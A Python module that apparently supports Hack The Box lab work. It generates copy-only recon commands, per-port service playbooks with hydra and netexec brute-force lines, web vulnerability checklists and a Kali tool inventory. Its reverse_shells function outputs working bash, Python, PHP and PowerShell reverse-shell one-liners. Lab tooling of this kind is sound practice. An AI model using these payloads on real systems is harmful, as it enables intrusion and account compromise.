"""HTB target workspace, Web Lab checklists, and Kali tool inventory.

Commands are generated for copying only. The tool never executes network
commands automatically.
"""
from __future__ import annotations

import ipaddress
import os
import re
import shlex
import shutil
from urllib.parse import urlparse

_HOST_RE = re.compile(r"^[A-Za-z0-9]([A-Za-z0-9\-]{0,61}[A-Za-z0-9])?"
                      r"(\.[A-Za-z0-9]([A-Za-z0-9\-]{0,61}[A-Za-z0-9])?)*$")


def validate_target(target: str) -> str:
    """Accept an IP address or hostname only; reject shell metacharacters."""
    target = (target or "").strip()
    if not target:
        raise ValueError("Target is empty.")
    try:
        return str(ipaddress.ip_address(target))
    except ValueError:
        pass
    if len(target) <= 253 and _HOST_RE.match(target):
        return target
    raise ValueError("Invalid target: enter an IP address or hostname only.")


def recon_commands(target: str) -> list[dict]:
    t = shlex.quote(validate_target(target))
    return [
        {"stage": "Connectivity check", "command": f"ping -c 3 {t}",
         "note": "Confirm the platform VPN is connected (tun0 interface) first."},
        {"stage": "Quick ports and versions",
         "command": f"nmap -sCV -T4 --top-ports 1000 -oA recon-quick {t}",
         "note": "Start here; most machines reveal themselves at this stage."},
        {"stage": "All TCP ports",
         "command": f"nmap -p- --min-rate 2000 -oA recon-alltcp {t}",
         "note": "Look for non-standard ports hiding services."},
        {"stage": "Versions and safe scripts on open ports",
         "command": f"nmap -sCV --script=default,safe -oA recon-services {t}",
         "note": "Restrict to the open ports found, e.g. -p 22,80,445."},
        {"stage": "Top UDP ports", "command": f"sudo nmap -sU --top-ports 100 -oA recon-udp {t}",
         "note": "DNS, SNMP or TFTP may expose additional entry points."},
        {"stage": "Operating system fingerprint", "command": f"sudo nmap -O -oA recon-os {t}",
         "note": "Informs the privilege-escalation playbook selection."},
        {"stage": "Known-vulnerability lookup by version",
         "command": "searchsploit <service> <version>",
         "note": "Match every service banner against the local Exploit-DB."},
    ]


def hosts_suggestion(target: str, hostname: str) -> str:
    t = validate_target(target)
    h = validate_target(hostname)
    return f"echo '{t} {h}' | sudo tee -a /etc/hosts"


SERVICE_PLAYBOOKS: dict[int, dict] = {
    21: {"service": "FTP", "checklist": ["Anonymous login", "Readable/writable files",
          "Server version and known vulnerabilities", "Reuse of discovered credentials"],
         "commands": ["ftp {target}", "nmap --script ftp-anon,ftp-syst -p21 {target}",
                      "hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ftp://{target}"]},
    22: {"service": "SSH", "checklist": ["Version banner", "Key vs password authentication",
          "Leaked keys in other loot", "Username enumeration if the version is vulnerable"],
         "commands": ["ssh user@{target}", "nmap --script ssh-auth-methods -p22 {target}",
                      "hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://{target}"]},
    23: {"service": "Telnet", "checklist": ["Banner and default credentials", "Cleartext protocol"],
         "commands": ["telnet {target}"]},
    25: {"service": "SMTP", "checklist": ["User enumeration via VRFY/EXPN", "Open relay",
          "Harvest usernames for wordlists"],
         "commands": ["smtp-user-enum -M VRFY -U /usr/share/seclists/Usernames/top-usernames-shortlist.txt -t {target}",
                      "nmap --script smtp-commands,smtp-enum-users -p25 {target}"]},
    53: {"service": "DNS", "checklist": ["Zone transfer (AXFR)", "Records revealing internal hosts",
          "Subdomain brute force"],
         "commands": ["dig @{target} example.htb AXFR", "dig @{target} example.htb ANY",
                      "dnsenum --dnsserver {target} example.htb"]},
    80: {"service": "HTTP", "checklist": ["See the full Web Lab checklists",
          "Virtual hosts, directories and hidden files", "Technology and CMS versions"],
         "commands": ["whatweb http://{target}", "nikto -h http://{target}",
                      "ffuf -u http://{target}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt"]},
    88: {"service": "Kerberos", "checklist": ["AS-REP roasting (no pre-auth accounts)",
          "Kerberoasting service accounts", "Clock synchronisation with the domain controller"],
         "commands": ["impacket-GetNPUsers domain.local/ -usersfile users.txt -dc-ip {target} -no-pass",
                      "impacket-GetUserSPNs domain.local/user:pass -dc-ip {target} -request"]},
    110: {"service": "POP3", "checklist": ["Default credentials", "Mail containing credentials"],
          "commands": ["nc {target} 110", "hydra -L users.txt -P /usr/share/wordlists/rockyou.txt pop3://{target}"]},
    111: {"service": "RPCbind/NFS", "checklist": ["Mountable NFS shares", "RPC services"],
          "commands": ["showmount -e {target}", "rpcinfo -p {target}"]},
    135: {"service": "MSRPC", "checklist": ["Enumeration via rpcclient", "Exposed endpoints"],
          "commands": ["rpcclient -U '' -N {target}"]},
    139: {"service": "NetBIOS/SMB", "checklist": ["See the SMB playbook (port 445)"],
          "commands": ["enum4linux-ng -A {target}"]},
    143: {"service": "IMAP", "checklist": ["Default credentials", "Mailboxes containing secrets"],
          "commands": ["nc {target} 143"]},
    389: {"service": "LDAP", "checklist": ["Anonymous bind/search",
           "Users, groups and account descriptions (passwords are often stored there)",
           "Password policy"],
          "commands": ["ldapsearch -x -H ldap://{target} -b 'DC=domain,DC=local'",
                       "ldapsearch -x -H ldap://{target} -s base namingContexts"]},
    443: {"service": "HTTPS", "checklist": ["TLS certificate SANs reveal virtual hosts",
           "See the full Web Lab checklists"],
          "commands": ["openssl s_client -connect {target}:443 </dev/null 2>/dev/null | openssl x509 -noout -text | grep -A1 'Subject Alternative Name'",
                       "whatweb https://{target}"]},
    445: {"service": "SMB", "checklist": ["Null session", "Readable/writable shares",
           "User enumeration and password policy", "Version vulnerabilities (e.g. EternalBlue)"],
          "commands": ["smbclient -L //{target} -N", "enum4linux-ng -A {target}",
                       "netexec smb {target} -u '' -p '' --shares",
                       "netexec smb {target} -u users.txt -p /usr/share/wordlists/rockyou.txt --continue-on-success"]},
    993: {"service": "IMAPS", "checklist": ["Default credentials", "Mail containing secrets"],
          "commands": ["openssl s_client -connect {target}:993"]},
    995: {"service": "POP3S", "checklist": ["Default credentials"],
          "commands": ["openssl s_client -connect {target}:995"]},
    1433: {"service": "MSSQL", "checklist": ["sa with empty/default password", "xp_cmdshell",
           "Linked servers"],
           "commands": ["impacket-mssqlclient sa:pass@{target}", "nmap --script ms-sql-info -p1433 {target}"]},
    1521: {"service": "Oracle DB", "checklist": ["SID enumeration", "Default credentials"],
           "commands": ["odat sidguesser -s {target}"]},
    2049: {"service": "NFS", "checklist": ["Mountable shares", "no_root_squash"],
           "commands": ["showmount -e {target}", "sudo mount -t nfs {target}:/share /mnt/nfs"]},
    3306: {"service": "MySQL/MariaDB", "checklist": ["root without password",
           "File read/write via INTO OUTFILE", "Reused credentials"],
           "commands": ["mysql -h {target} -u root -p",
                        "nmap --script mysql-info,mysql-empty-password -p3306 {target}"]},
    3389: {"service": "RDP", "checklist": ["NLA enabled?", "Version vulnerabilities (BlueKeep)",
           "Password spraying with caution"],
           "commands": ["nmap --script rdp-enum-encryption -p3389 {target}",
                        "xfreerdp /v:{target} /u:user /p:pass"]},
    5432: {"service": "PostgreSQL", "checklist": ["Default postgres account",
           "COPY TO PROGRAM command execution"],
           "commands": ["psql -h {target} -U postgres"]},
    5900: {"service": "VNC", "checklist": ["No authentication or weak password"],
           "commands": ["nmap --script vnc-info,realvnc-auth-bypass -p5900 {target}"]},
    5985: {"service": "WinRM", "checklist": ["Valid credentials from loot", "Pass-the-hash"],
           "commands": ["evil-winrm -i {target} -u user -p pass",
                        "netexec winrm {target} -u user -p pass"]},
    6379: {"service": "Redis", "checklist": ["No authentication",
           "Write SSH keys or a webshell via CONFIG"],
           "commands": ["redis-cli -h {target} INFO", "redis-cli -h {target} KEYS '*'"]},
    8080: {"service": "HTTP-alt", "checklist": ["Admin panels (Tomcat/Jenkins)", "See Web Lab"],
           "commands": ["whatweb http://{target}:8080",
                        "ffuf -u http://{target}:8080/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt"]},
    8443: {"service": "HTTPS-alt", "checklist": ["Admin panels", "Certificate SANs", "See Web Lab"],
           "commands": ["whatweb https://{target}:8443"]},
    27017: {"service": "MongoDB", "checklist": ["No authentication", "Exposed databases"],
            "commands": ["mongosh --host {target} --eval 'db.adminCommand(\"listDatabases\")'"]},
}


def playbook_for_port(port: int, target: str) -> dict:
    t = validate_target(target)
    port = int(port)
    pb = SERVICE_PLAYBOOKS.get(port)
    if pb is None:
        return {"port": port, "service": "Unknown",
                "checklist": ["Identify the service banner and version",
                              "Connect with nc and read the greeting",
                              "Search searchsploit by version"],
                "commands": [f"nc -nv {shlex.quote(t)} {port}",
                             f"nmap -sCV -p{port} {shlex.quote(t)}"]}
    return {"port": port, "service": pb["service"], "checklist": list(pb["checklist"]),
            "commands": [c.format(target=t) for c in pb["commands"]]}


def playbooks_for_ports(ports: list[int], target: str) -> list[dict]:
    return [playbook_for_port(p, target) for p in ports]


WEB_CHECKLISTS: dict[str, dict] = {
    "recon": {"title": "Web reconnaissance", "items": [
        "robots.txt, sitemap.xml and page-source comments",
        "Hidden files: .git, .env, backups, source maps",
        "Links and API endpoints inside JavaScript",
        "Technology fingerprinting; CMS and plugin versions",
        "Virtual hosts, subdomains, directories and files with multiple extensions",
        "Security headers, cookies, CORS, CSP and WAF presence"]},
    "sqli": {"title": "SQL injection", "items": [
        "Every GET/POST/cookie/header parameter: quote, boolean and time-based probes",
        "UNION-based extraction; column count and database type",
        "Blind injection with sqlmap at a conservative rate",
        "Second-order injection via stored fields",
        "Classic authentication bypass"]},
    "xss": {"title": "Cross-site scripting (XSS)", "items": [
        "Reflection context: HTML, attribute or JavaScript",
        "Stored XSS in comments and profiles",
        "DOM XSS via location/hash and innerHTML",
        "Filter and CSP bypasses",
        "Session impact assessment in the lab only"]},
    "ssti": {"title": "Server-side template injection (SSTI)", "items": [
        "{{7*7}}, ${7*7} and #{7*7} to identify the engine",
        "Known escalation chains for Jinja2/Twig/Freemarker/ERB",
        "Sandbox escape towards RCE"]},
    "xxe": {"title": "XML external entities (XXE)", "items": [
        "XML/SVG/DOCX uploads with external entities",
        "Blind XXE via an out-of-band listener",
        "Local file disclosure and internal SSRF"]},
    "ssrf": {"title": "Server-side request forgery (SSRF)", "items": [
        "Image fetch, webhook and import URLs",
        "Localhost, internal ports and cloud metadata endpoints",
        "Allowlist bypasses: redirects, DNS and IP encodings",
        "Blind SSRF via out-of-band callbacks"]},
    "lfi": {"title": "Local file inclusion / path traversal", "items": [
        "Repeated ../, double encoding, legacy null byte",
        "php://filter source disclosure",
        "Log poisoning towards RCE",
        "Configuration files and stored credentials"]},
    "idor": {"title": "IDOR / BOLA", "items": [
        "Sequential IDs and UUIDs in every request",
        "Two accounts for horizontal and vertical comparison",
        "HTTP method changes and added parameters",
        "APIs without object-level ownership checks"]},
    "upload": {"title": "File upload", "items": [
        "Double extensions, case variation and forged MIME types",
        "Image/code polyglots",
        "Zip Slip during archive extraction",
        "Storage location and executability",
        "SVG-based XSS/XXE"]},
    "jwt": {"title": "JWT and sessions", "items": [
        "alg=none and signature removal",
        "Weak HMAC secret cracking: hashcat -m 16500",
        "kid injection",
        "RS256 to HS256 confusion",
        "Claim tampering: role and user id",
        "Cookies without HttpOnly/Secure"]},
    "api": {"title": "API security", "items": [
        "Swagger/OpenAPI exposure and GraphQL introspection",
        "Mass assignment on create/update",
        "Function-level authorization failures (BFLA)",
        "Missing rate limiting and account lockout",
        "Legacy API versions beside current ones"]},
    "auth": {"title": "Authentication and business logic", "items": [
        "Default credentials and controlled password spraying",
        "Password reset: predictable tokens and Host-header poisoning",
        "2FA bypass and race conditions",
        "Negative price/quantity and coupon reuse",
        "Username enumeration via error messages"]},
}


def ffuf_commands(url: str,
                  wordlist: str = "/usr/share/seclists/Discovery/Web-Content/common.txt",
                  vhost_wordlist: str = "/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt") -> list[dict]:
    url = (url or "").strip()
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https") or not parsed.netloc:
        raise ValueError("Invalid URL: it must start with http:// or https://.")
    if any(ch in url for ch in " \t\n;|&$`\"'"):
        raise ValueError("URL contains disallowed characters.")
    base = url.rstrip("/")
    host = parsed.hostname or ""
    return [
        {"title": "Directory and file discovery",
         "command": f"ffuf -u {shlex.quote(base + '/FUZZ')} -w {shlex.quote(wordlist)} -mc 200,204,301,302,307,401,403 -t 40"},
        {"title": "Files with extensions",
         "command": f"ffuf -u {shlex.quote(base + '/FUZZ')} -w {shlex.quote(wordlist)} -e .php,.txt,.bak,.old,.zip,.json -mc 200,301,302,403 -t 40"},
        {"title": "Virtual-host discovery",
         "command": f"ffuf -u {shlex.quote(base)} -H {shlex.quote('Host: FUZZ.' + host)} -w {shlex.quote(vhost_wordlist)} -fs <default-response-size>"},
        {"title": "Parameter discovery",
         "command": f"ffuf -u {shlex.quote(base + '/?FUZZ=test')} -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs <default-response-size>"},
    ]


def reverse_shells(lhost: str, lport: int) -> list[dict]:
    host = validate_target(lhost)
    port = int(lport)
    if not (1 <= port <= 65535):
        raise ValueError("Invalid port.")
    return [
        {"name": "Listener", "command": f"nc -lvnp {port}"},
        {"name": "bash", "command": f"bash -i >& /dev/tcp/{host}/{port} 0>&1"},
        {"name": "python3", "command": f"python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"{host}\",{port}));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(\"bash\")'"},
        {"name": "php", "command": f"php -r '$s=fsockopen(\"{host}\",{port});exec(\"bash -i <&3 >&3 2>&3\");'"},
        {"name": "powershell", "command": f"powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('{host}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length))-ne 0){{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write(([text.encoding]::ASCII).GetBytes($r),0,$r.Length)}}\""},
        {"name": "TTY upgrade", "command": "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'  # then Ctrl+Z, stty raw -echo; fg; export TERM=xterm"},
    ]


KALI_TOOLS: list[tuple[str, str, str]] = [
    ("nmap", "Reconnaissance", "nmap"), ("ffuf", "Web", "ffuf"),
    ("gobuster", "Web", "gobuster"), ("sqlmap", "Web", "sqlmap"),
    ("nuclei", "Web", "nuclei"), ("nikto", "Web", "nikto"), ("whatweb", "Web", "whatweb"),
    ("hydra", "Passwords", "hydra"), ("john", "Hash cracking", "john"),
    ("hashcat", "Hash cracking", "hashcat"),
    ("smbclient", "SMB/AD", "smbclient"), ("enum4linux-ng", "SMB/AD", "enum4linux-ng"),
    ("ldapsearch", "SMB/AD", "ldap-utils"), ("kerbrute", "SMB/AD", "kerbrute"),
    ("impacket-secretsdump", "SMB/AD", "impacket-scripts"),
    ("evil-winrm", "SMB/AD", "evil-winrm"), ("netexec", "SMB/AD", "netexec"),
    ("bloodhound-python", "SMB/AD", "bloodhound.py"),
    ("searchsploit", "Exploitation", "exploitdb"),
    ("msfconsole", "Exploitation", "metasploit-framework"),
    ("binwalk", "Forensics", "binwalk"), ("exiftool", "Forensics", "libimage-exiftool-perl"),
    ("tshark", "Forensics", "tshark"), ("strings", "Binary", "binutils"),
    ("radare2", "Binary", "radare2"), ("ghidra", "Binary", "ghidra"),
    ("checksec", "Binary", "checksec"),
    ("jadx", "Android", "jadx"), ("apktool", "Android", "apktool"),
    ("aapt2", "Android", "aapt"), ("apksigner", "Android", "apksigner"),
    ("adb", "Android", "adb"), ("frida", "Android", "frida-tools"),
    ("steghide", "Steganography", "steghide"), ("zsteg", "Steganography", "zsteg"),
    ("tesseract", "OCR", "tesseract-ocr"),
    ("volatility3", "Forensics", "volatility3"), ("yara", "Forensics", "yara"),
    ("capa", "Forensics", "capa"), ("floss", "Forensics", "floss"),
    ("unsquashfs", "Firmware", "squashfs-tools"),
    ("qemu-system-arm", "Firmware", "qemu-system-arm"),
    ("seclists", "Wordlists", "seclists"),
]


def detect_tools() -> list[dict]:
    out = []
    for name, category, package in KALI_TOOLS:
        if name == "seclists":
            path = "/usr/share/seclists" if os.path.isdir("/usr/share/seclists") else None
        else:
            path = shutil.which(name)
        out.append({"name": name, "category": category, "installed": bool(path),
                    "path": path, "apt_package": package,
                    "install_command": f"sudo apt install -y {package}" if not path else ""})
    return out
